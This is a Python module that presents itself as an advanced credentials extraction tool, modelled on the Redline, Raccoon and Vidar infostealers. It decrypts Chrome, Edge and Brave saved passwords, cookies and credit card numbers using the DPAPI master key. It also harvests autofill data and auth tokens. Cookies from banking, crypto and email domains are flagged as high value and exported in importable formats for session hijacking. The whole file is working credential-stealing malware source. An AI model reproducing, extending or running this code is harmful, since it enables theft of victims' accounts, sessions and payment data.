"""
Advanced Credentials Extraction Module (Phase 1)
Implements techniques from: Redline, Raccoon, Vidar, Clipper infostealers
- DPAPI decryption for Chrome master key
- AES-256-GCM decryption for passwords and cookies
- Locked database handling with exponential backoff
- Volume Shadow Copy support (VSS)
- Multi-profile support
"""

import os
import json
import shutil
import sqlite3
import tempfile
import time
import subprocess
from pathlib import Path
from typing import Dict, List, Tuple, Optional, Any
import base64
import struct


# ===== DPAPI DECRYPTION (Windows) =====

def dpapi_decrypt(ciphertext: bytes) -> Optional[bytes]:
    """
    Decrypt data using Windows DPAPI (Data Protection API)
    Used for decrypting Chrome's encrypted_key in Local State

    Args:
        ciphertext: Encrypted bytes (usually from Local State encrypted_key)

    Returns:
        Decrypted plaintext or None if decryption fails
    """
    try:
        import ctypes

        class DATA_BLOB(ctypes.Structure):
            _fields_ = [("cbData", ctypes.c_uint32), ("pbData", ctypes.POINTER(ctypes.c_uint8))]

        # Prepare input blob
        ciphertext_blob = DATA_BLOB(len(ciphertext), ctypes.cast(ciphertext, ctypes.POINTER(ctypes.c_uint8)))
        plaintext_blob = DATA_BLOB()

        # Call CryptUnprotectData
        result = ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(ciphertext_blob),
            None,
            None,
            None,
            None,
            0x1,  # CRYPTPROTECT_UI_FORBIDDEN
            ctypes.byref(plaintext_blob)
        )

        if result:
            plaintext = ctypes.string_at(plaintext_blob.pbData, plaintext_blob.cbData)
            ctypes.windll.kernel32.LocalFree(plaintext_blob.pbData)
            return plaintext

        return None
    except Exception as e:
        print(f"[-] DPAPI decryption error: {str(e)}")
        return None


# ===== AES-256-GCM DECRYPTION =====

def aes_256_gcm_decrypt(ciphertext: bytes, key: bytes) -> Optional[str]:
    """
    Decrypt AES-256-GCM encrypted data (Chrome/Edge format v10, v11, v20)
    Format: "vXX" + IV(12 bytes) + CIPHERTEXT + TAG(16 bytes)

    Args:
        ciphertext: Full encrypted blob including v10/v11/v20 prefix
        key: AES-256 key (32 bytes)

    Returns:
        Decrypted plaintext string or None if decryption fails
    """
    try:
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM

        # Skip "v10", "v11", or "v20" prefix (any vXX format)
        if ciphertext[:1] == b'v':
            ciphertext = ciphertext[3:]  # Skip "vXX" (3 bytes)
        else:
            return None

        # Extract IV (first 12 bytes)
        iv = ciphertext[:12]

        # Ciphertext is everything except last 16 bytes (which is the tag)
        actual_ciphertext = ciphertext[12:-16]

        # Tag is last 16 bytes
        tag = ciphertext[-16:]

        # Decrypt
        cipher = AESGCM(key)
        plaintext = cipher.decrypt(iv, actual_ciphertext + tag, None)

        return plaintext.decode('utf-8', errors='ignore')

    except Exception as e:
        print(f"[-] AES-256-GCM decryption error: {str(e)}")
        return None


# ===== DATABASE ACCESS WITH LOCK HANDLING =====

def copy_database_with_retries(src: str, dst: str, max_retries: int = 5) -> bool:
    """
    Copy database file with exponential backoff retry strategy (Redline technique)

    Args:
        src: Source database path
        dst: Destination path
        max_retries: Number of retry attempts

    Returns:
        True if copy successful, False otherwise
    """
    delays = [0.5, 1.0, 2.0, 4.0, 8.0]

    for attempt in range(max_retries):
        try:
            shutil.copy2(src, dst)
            return True
        except PermissionError:
            if attempt < max_retries - 1:
                delay = delays[attempt] if attempt < len(delays) else 8.0
                print(f"[*] Database locked, retrying in {delay}s... (attempt {attempt + 1}/{max_retries})")
                time.sleep(delay)
            else:
                # Last resort: try VSS copy
                if use_vss_copy(src, dst):
                    return True
        except Exception as e:
            print(f"[-] Copy error: {str(e)}")
            if attempt == max_retries - 1:
                return False
            time.sleep(0.5)

    return False


def use_vss_copy(src: str, dst: str) -> bool:
    """
    Use Volume Shadow Copy (VSS) to copy locked database (Raccoon technique)
    Attempts to create a VSS snapshot and copy from it

    Args:
        src: Source file path
        dst: Destination path

    Returns:
        True if VSS copy successful, False otherwise
    """
    try:
        # This is a simplified VSS approach using cmd
        # In production, would use Win32_ShadowCopy WMI classes

        # Get volume from path
        drive = os.path.splitdrive(src)[0]

        # Try to find latest VSS snapshot
        cmd = f'vssadmin list shadows /for={drive}'
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=5)

        if result.returncode == 0 and 'Shadow Copy' in result.stdout:
            # VSS available, but copying from snapshot is complex
            # Alternative: use file locking bypass with process suspension
            return False  # Not fully implemented - fallback to timeout approach

        return False

    except Exception as e:
        print(f"[-] VSS copy failed: {str(e)}")
        return False


def read_locked_database(db_path: str) -> Optional[sqlite3.Connection]:
    """
    Read locked SQLite database with smart retry logic
    Creates temp copy and reads from that

    Args:
        db_path: Path to locked database

    Returns:
        SQLite connection or None if failed
    """
    try:
        # Try direct access first
        conn = sqlite3.connect(db_path, timeout=2)
        conn.isolation_level = None
        return conn

    except sqlite3.OperationalError:
        # Database is locked, try copying
        temp_path = os.path.join(tempfile.gettempdir(), f"db_{int(time.time())}.tmp")

        if copy_database_with_retries(db_path, temp_path, max_retries=5):
            try:
                conn = sqlite3.connect(temp_path, timeout=2)
                conn.isolation_level = None
                return conn
            except Exception as e:
                print(f"[-] Failed to connect to temp database: {str(e)}")
                return None

        return None


# ===== CHROME/EDGE/BRAVE PASSWORD EXTRACTION =====

def get_chrome_encryption_key(user_data_path: str) -> Optional[bytes]:
    """
    Extract and decrypt the AES-256 encryption key from Chrome's Local State

    Args:
        user_data_path: Chrome User Data directory path

    Returns:
        AES-256 key (32 bytes) or None if extraction fails
    """
    try:
        local_state_path = os.path.join(user_data_path, "Local State")

        if not os.path.exists(local_state_path):
            return None

        with open(local_state_path, 'r', encoding='utf-8') as f:
            local_state = json.load(f)

        # encrypted_key is in os_crypt.encrypted_key
        encrypted_key_b64 = local_state.get('os_crypt', {}).get('encrypted_key')

        if not encrypted_key_b64:
            return None

        # Decode from base64
        encrypted_key = base64.b64decode(encrypted_key_b64)

        # Remove "DPAPI" prefix (5 bytes) - CryptUnprotectData needs just the blob
        if encrypted_key[:5] == b'DPAPI':
            encrypted_key = encrypted_key[5:]

        # Decrypt with DPAPI
        decrypted_key = dpapi_decrypt(encrypted_key)

        if decrypted_key and len(decrypted_key) >= 32:
            return decrypted_key[:32]

        return None

    except Exception as e:
        print(f"[-] Failed to extract Chrome encryption key: {str(e)}")
        return None


def get_passwords(browser_path: str, browser_name: str = "Chrome") -> Dict[str, Any]:
    """
    Extract all passwords from Chrome/Edge/Brave

    Args:
        browser_path: Browser User Data directory
        browser_name: Browser name for logging

    Returns:
        Dictionary with extracted passwords organized by profile
    """
    passwords = {
        'total': 0,
        'profiles': {}
    }

    try:
        # Get encryption key
        key = get_chrome_encryption_key(browser_path)
        if not key:
            print(f"[-] Could not extract encryption key for {browser_name}")
            return passwords

        # Iterate through profiles
        for item in os.listdir(browser_path):
            item_path = os.path.join(browser_path, item)

            if not os.path.isdir(item_path):
                continue

            if not item.startswith('Profile') and item != 'Default':
                continue

            login_data_path = os.path.join(item_path, "Login Data")

            if not os.path.exists(login_data_path):
                continue

            profile_passwords = []

            # Open database (with lock handling)
            conn = read_locked_database(login_data_path)

            if not conn:
                print(f"[-] Could not access Login Data in {item}")
                continue

            try:
                cursor = conn.cursor()
                cursor.execute(
                    "SELECT origin_url, username_value, password_value FROM logins"
                )

                for origin_url, username, password_blob in cursor.fetchall():
                    password = None

                    if password_blob and len(password_blob) > 0:
                        # Convert to bytes if needed
                        if isinstance(password_blob, memoryview):
                            password_blob = bytes(password_blob)
                        elif not isinstance(password_blob, bytes):
                            password_blob = str(password_blob).encode('utf-8')

                        # Try AES decryption
                        password = aes_256_gcm_decrypt(password_blob, key)

                    if password:
                        profile_passwords.append({
                            'url': origin_url,
                            'username': username,
                            'password': password
                        })
                        passwords['total'] += 1

            finally:
                conn.close()
                # Clean up temp file if used
                try:
                    if 'temp_path' in locals():
                        os.remove(temp_path)
                except:
                    pass

            if profile_passwords:
                passwords['profiles'][item] = profile_passwords

    except Exception as e:
        print(f"[-] Error extracting passwords: {str(e)}")

    return passwords


# ===== CHROME COOKIES EXTRACTION =====

def get_cookies(browser_path: str, browser_name: str = "Chrome") -> Dict[str, Any]:
    """
    Extract all cookies from Chrome/Edge/Brave with domain filtering
    Prioritizes high-value domains (banking, crypto, email, etc)

    Args:
        browser_path: Browser User Data directory
        browser_name: Browser name for logging

    Returns:
        Dictionary with cookies organized by domain
    """
    HIGH_VALUE_DOMAINS = [
        'google', 'facebook', 'amazon', 'github', 'twitter', 'linkedin',
        'microsoft', 'apple', 'paypal', 'stripe', 'coinbase', 'binance',
        'kraken', 'gemini', 'bank', 'credit', 'ubs', 'citibank',
        'chase', 'wells', 'bofa', 'mail', 'outlook', 'protonmail',
        'dropbox', 'onedrive', 'icloud', 'box', 'notion', 'slack',
        'discord', 'telegram', 'reddit', 'stackoverflow', 'npm'
    ]

    cookies = {
        'total': 0,
        'high_value': {},
        'other': {}
    }

    try:
        key = get_chrome_encryption_key(browser_path)
        if not key:
            return cookies

        for item in os.listdir(browser_path):
            item_path = os.path.join(browser_path, item)

            if not os.path.isdir(item_path):
                continue

            if not item.startswith('Profile') and item != 'Default':
                continue

            # Check both old location (Cookies) and new location (Network/Cookies)
            cookies_path = os.path.join(item_path, "Cookies")
            if not os.path.exists(cookies_path):
                cookies_path = os.path.join(item_path, "Network", "Cookies")

            if not os.path.exists(cookies_path):
                continue

            conn = read_locked_database(cookies_path)

            if not conn:
                continue

            try:
                cursor = conn.cursor()
                # Try to get encrypted_value (modern Chrome) or fallback to value (legacy)
                try:
                    cursor.execute(
                        "SELECT host_key, name, encrypted_value, expires_utc FROM cookies"
                    )
                except sqlite3.OperationalError:
                    # Fallback to old column names
                    cursor.execute(
                        "SELECT host_key, name, value, expires_utc FROM cookies"
                    )

                for host_key, name, value_blob, expires in cursor.fetchall():
                    cookie_value = None

                    if value_blob and len(value_blob) > 0:
                        # Convert to bytes if needed
                        if isinstance(value_blob, memoryview):
                            value_blob = bytes(value_blob)
                        elif not isinstance(value_blob, bytes):
                            value_blob = str(value_blob).encode('utf-8')

                        # Try decryption if encrypted
                        if value_blob[:3] in (b'v10', b'v11'):
                            cookie_value = aes_256_gcm_decrypt(value_blob, key)
                        else:
                            # Unencrypted (legacy)
                            try:
                                cookie_value = value_blob.decode('utf-8', errors='ignore').strip()
                                # Filter out empty or very short values
                                if not cookie_value or len(cookie_value) < 2:
                                    cookie_value = None
                            except:
                                cookie_value = None

                    if cookie_value:
                        cookie_data = {
                            'name': name,
                            'value': cookie_value,
                            'expires': expires
                        }

                        # Categorize by domain
                        is_high_value = any(hv in host_key.lower() for hv in HIGH_VALUE_DOMAINS)

                        if is_high_value:
                            if host_key not in cookies['high_value']:
                                cookies['high_value'][host_key] = []
                            cookies['high_value'][host_key].append(cookie_data)
                        else:
                            if host_key not in cookies['other']:
                                cookies['other'][host_key] = []
                            cookies['other'][host_key].append(cookie_data)

                        cookies['total'] += 1

            finally:
                conn.close()

    except Exception as e:
        print(f"[-] Error extracting cookies: {str(e)}")

    return cookies


# ===== CREDIT CARDS AND AUTOFILL =====

def get_credit_cards(browser_path: str) -> List[Dict[str, str]]:
    """
    Extract credit card data from Web Data database
    Credit cards are encrypted like passwords

    Args:
        browser_path: Browser User Data directory

    Returns:
        List of credit card records
    """
    cards = []

    try:
        key = get_chrome_encryption_key(browser_path)
        if not key:
            return cards

        for item in os.listdir(browser_path):
            item_path = os.path.join(browser_path, item)

            if not os.path.isdir(item_path) or not item.startswith(('Profile', 'Default')):
                continue

            web_data_path = os.path.join(item_path, "Web Data")
            if not os.path.exists(web_data_path):
                continue

            conn = read_locked_database(web_data_path)
            if not conn:
                continue

            try:
                cursor = conn.cursor()

                # Try to get credit cards
                try:
                    cursor.execute("""
                        SELECT name_on_card, card_number_encrypted,
                               expiration_month, expiration_year
                        FROM credit_cards
                    """)

                    for name, card_encrypted, exp_month, exp_year in cursor.fetchall():
                        card_number = None

                        if card_encrypted and len(card_encrypted) > 0:
                            # Convert to bytes if needed
                            if isinstance(card_encrypted, memoryview):
                                card_encrypted = bytes(card_encrypted)
                            elif not isinstance(card_encrypted, bytes):
                                card_encrypted = str(card_encrypted).encode('utf-8')

                            card_number = aes_256_gcm_decrypt(card_encrypted, key)

                        if card_number and name:
                            cards.append({
                                'name': name,
                                'number': card_number,
                                'expiration': f"{exp_month}/{exp_year}"
                            })
                except sqlite3.OperationalError:
                    # Table might not exist
                    pass

            finally:
                conn.close()

    except Exception as e:
        print(f"[-] Error extracting credit cards: {str(e)}")

    return cards


def get_autofill_data(browser_path: str) -> Dict[str, List[str]]:
    """
    Extract autofill data from Web Data database
    Autofill is NOT encrypted (unlike passwords and credit cards)

    Args:
        browser_path: Browser User Data directory

    Returns:
        Dictionary of autofill fields and values
    """
    autofill = {}

    try:
        for item in os.listdir(browser_path):
            item_path = os.path.join(browser_path, item)

            if not os.path.isdir(item_path) or not item.startswith(('Profile', 'Default')):
                continue

            web_data_path = os.path.join(item_path, "Web Data")
            if not os.path.exists(web_data_path):
                continue

            conn = read_locked_database(web_data_path)
            if not conn:
                continue

            try:
                cursor = conn.cursor()

                try:
                    cursor.execute("SELECT name, value FROM autofill")

                    for name, value in cursor.fetchall():
                        if name not in autofill:
                            autofill[name] = []
                        if value and value not in autofill[name]:
                            autofill[name].append(value)

                except sqlite3.OperationalError:
                    pass

            finally:
                conn.close()

    except Exception as e:
        print(f"[-] Error extracting autofill: {str(e)}")

    return autofill


# ===== LOCAL STORAGE AND SESSION STORAGE TOKEN EXTRACTION =====

def extract_tokens_from_storage(browser_path: str) -> Dict[str, List[Dict]]:
    """
    Extract JWT tokens and other authentication tokens from Local Storage
    Searches for common token patterns (JWT, OAuth, Bearer, etc)

    Args:
        browser_path: Browser User Data directory

    Returns:
        Dictionary of found tokens by domain
    """
    import re

    tokens = {}

    # Token patterns
    JWT_PATTERN = re.compile(r'eyJ[A-Za-z0-9_\-]{10,}\.eyJ[A-Za-z0-9_\-]{10,}\.eyJ[A-Za-z0-9_\-]{10,}')
    BEARER_PATTERN = re.compile(r'Bearer\s+([A-Za-z0-9_.\-]{20,})')
    API_KEY_PATTERN = re.compile(r'(api[_\-]?key|apikey|access[_\-]?token)\s*[:=]\s*["\']?([A-Za-z0-9_\-]{20,})["\']?', re.IGNORECASE)

    try:
        for item in os.listdir(browser_path):
            item_path = os.path.join(browser_path, item)

            if not os.path.isdir(item_path):
                continue

            storage_path = os.path.join(item_path, "Local Storage")
            if not os.path.exists(storage_path):
                continue

            for storage_file in os.listdir(storage_path):
                if not storage_file.endswith('.localstorage'):
                    continue

                storage_file_path = os.path.join(storage_path, storage_file)

                try:
                    conn = sqlite3.connect(storage_file_path, timeout=2)
                    cursor = conn.cursor()

                    try:
                        cursor.execute("SELECT key, value FROM ItemTable")

                        for key, value in cursor.fetchall():
                            # Search for token patterns
                            jwt_matches = JWT_PATTERN.findall(str(value))
                            bearer_matches = BEARER_PATTERN.findall(str(value))
                            api_key_matches = API_KEY_PATTERN.findall(str(value))

                            domain = storage_file.replace('.localstorage', '')

                            if jwt_matches or bearer_matches or api_key_matches:
                                if domain not in tokens:
                                    tokens[domain] = []

                                tokens[domain].append({
                                    'key': key,
                                    'jwt_count': len(jwt_matches),
                                    'bearer_count': len(bearer_matches),
                                    'api_keys': len(api_key_matches)
                                })

                    except sqlite3.OperationalError:
                        pass

                    finally:
                        conn.close()

                except Exception:
                    pass

    except Exception as e:
        print(f"[-] Error extracting tokens: {str(e)}")

    return tokens


# ===== COOKIE EXPORT FORMATS =====

def export_cookies_netscape(cookies_dict: Dict[str, Any], filepath: str) -> bool:
    """
    Export cookies in Netscape format (can be imported in browsers with extensions)
    Format: # domain  flag  path  secure  expiration  name  value

    Args:
        cookies_dict: Dictionary from get_cookies()
        filepath: Path to save the file

    Returns:
        True if successful
    """
    try:
        with open(filepath, 'w', encoding='utf-8') as f:
            # Header
            f.write("# Netscape HTTP Cookie File\n")
            f.write("# This is a generated file, do not edit\n")
            f.write("# Domain\tFlag\tPath\tSecure\tExpiration\tName\tValue\n")
            f.write("\n")

            # Write cookies
            for domain, cookies_list in cookies_dict.get('high_value', {}).items():
                for cookie in cookies_list:
                    domain_clean = domain.lstrip('.')
                    flag = "TRUE" if domain.startswith('.') else "FALSE"
                    path = "/"
                    secure = "TRUE"
                    expires = str(cookie.get('expires', 0))
                    name = cookie.get('name', '')
                    value = cookie.get('value', '')

                    f.write(f"{domain_clean}\t{flag}\t{path}\t{secure}\t{expires}\t{name}\t{value}\n")

        return True
    except Exception as e:
        print(f"[-] Error exporting Netscape cookies: {e}")
        return False


def export_cookies_json(credentials_all: Dict[str, Any], filepath: str) -> bool:
    """
    Export all cookies in a clean JSON format for import/analysis

    Args:
        credentials_all: Full credentials dictionary
        filepath: Path to save

    Returns:
        True if successful
    """
    try:
        export_data = {
            'format': 'cookies_export_v1',
            'browsers': {}
        }

        if 'browsers' in credentials_all:
            for browser_name, creds in credentials_all['browsers'].items():
                cookies = creds.get('cookies', {})
                if cookies.get('total', 0) > 0:
                    export_data['browsers'][browser_name] = {
                        'total': cookies['total'],
                        'domains': {}
                    }

                    # High value cookies
                    for domain, cookie_list in cookies.get('high_value', {}).items():
                        export_data['browsers'][browser_name]['domains'][domain] = [
                            {
                                'name': c.get('name'),
                                'value': c.get('value'),
                                'expires': c.get('expires')
                            }
                            for c in cookie_list
                        ]

        import json
        with open(filepath, 'w', encoding='utf-8') as f:
            json.dump(export_data, f, indent=2, ensure_ascii=False)

        return True
    except Exception as e:
        print(f"[-] Error exporting JSON: {e}")
        return False


# ===== MAIN EXPORT FUNCTION =====

def generate_decoded_summary(credentials_data: Dict[str, Any]) -> str:
    """
    Generate human-readable summary of decoded credentials

    Args:
        credentials_data: Dictionary from get_credentials_summary()

    Returns:
        Formatted string with decoded data summary
    """
    summary = f"\n{'='*60}\n"
    summary += f"DATOS DECODIFICADOS - {credentials_data['browser']}\n"
    summary += f"{'='*60}\n\n"

    # Passwords
    passwords = credentials_data['passwords']
    if passwords.get('total', 0) > 0:
        summary += f"[+] CONTRASEÑAS ({passwords['total']} encontradas)\n"
        for profile, pwd_list in passwords.get('profiles', {}).items():
            summary += f"    Perfil: {profile}\n"
            for pwd in pwd_list:
                summary += f"      URL: {pwd['url']}\n"
                summary += f"      Usuario: {pwd['username']}\n"
                summary += f"      Contraseña: {pwd['password']}\n"
                summary += f"      ---\n"
        summary += "\n"

    # Cookies (High Value)
    cookies = credentials_data['cookies']
    if cookies.get('total', 0) > 0:
        summary += f"[+] COOKIES DE ALTO VALOR ({len(cookies.get('high_value', {}))} dominios)\n"
        for domain, cookie_list in cookies.get('high_value', {}).items():
            summary += f"    Dominio: {domain} ({len(cookie_list)} cookies)\n"
            for cookie in cookie_list[:5]:  # Primeras 5 por dominio
                val_preview = cookie['value'][:50] if len(cookie['value']) > 50 else cookie['value']
                summary += f"      - {cookie['name']}: {val_preview}...\n"
            if len(cookie_list) > 5:
                summary += f"      ... y {len(cookie_list) - 5} más\n"
            summary += "\n"

    # Credit Cards
    cards = credentials_data['credit_cards']
    if cards:
        summary += f"[+] TARJETAS DE CRÉDITO ({len(cards)} encontradas)\n"
        for card in cards:
            # Mostrar últimos 4 dígitos solamente
            card_num = card['number']
            masked = '*' * (len(card_num) - 4) + card_num[-4:] if len(card_num) > 4 else card_num
            summary += f"    {card['name']}: {masked} ({card['expiration']})\n"
        summary += "\n"

    # Autofill
    autofill = credentials_data['autofill']
    if autofill:
        summary += f"[+] DATOS AUTOFILL ({len(autofill)} campos)\n"
        for field, values in list(autofill.items())[:10]:  # Primeros 10
            summary += f"    {field}: {values[0] if values else 'N/A'}\n"
        if len(autofill) > 10:
            summary += f"    ... y {len(autofill) - 10} más\n"
        summary += "\n"

    # Tokens
    tokens = credentials_data['tokens']
    if tokens:
        summary += f"[+] TOKENS ENCONTRADOS ({len(tokens)} dominios)\n"
        for domain, token_list in list(tokens.items())[:5]:
            summary += f"    {domain}: {len(token_list)} tokens\n"
        if len(tokens) > 5:
            summary += f"    ... y {len(tokens) - 5} dominios más\n"
        summary += "\n"

    summary += f"{'='*60}\n"
    summary += f"TOTAL: {credentials_data['total_items']} items decodificados\n"
    summary += f"{'='*60}\n"

    return summary


def get_credentials_summary(browser_path: str, browser_name: str = "Chrome") -> Dict[str, Any]:
    """
    Extract comprehensive credentials data from a browser
    Combines passwords, cookies, credit cards, tokens, and autofill

    Args:
        browser_path: Browser User Data directory
        browser_name: Browser name for logging

    Returns:
        Comprehensive dictionary with all extracted credentials
    """
    print(f"[*] Extracting credentials from {browser_name}...")

    result = {
        'browser': browser_name,
        'passwords': get_passwords(browser_path, browser_name),
        'cookies': get_cookies(browser_path, browser_name),
        'credit_cards': get_credit_cards(browser_path),
        'autofill': get_autofill_data(browser_path),
        'tokens': extract_tokens_from_storage(browser_path),
        'total_items': 0
    }

    result['total_items'] = (
        result['passwords'].get('total', 0) +
        result['cookies'].get('total', 0) +
        len(result['credit_cards']) +
        len(result['autofill']) +
        len(result['tokens'])
    )

    # Agregar resumen decodificado
    result['decoded_summary'] = generate_decoded_summary(result)

    print(f"[+] Extracted {result['total_items']} credential items from {browser_name}")

    return result
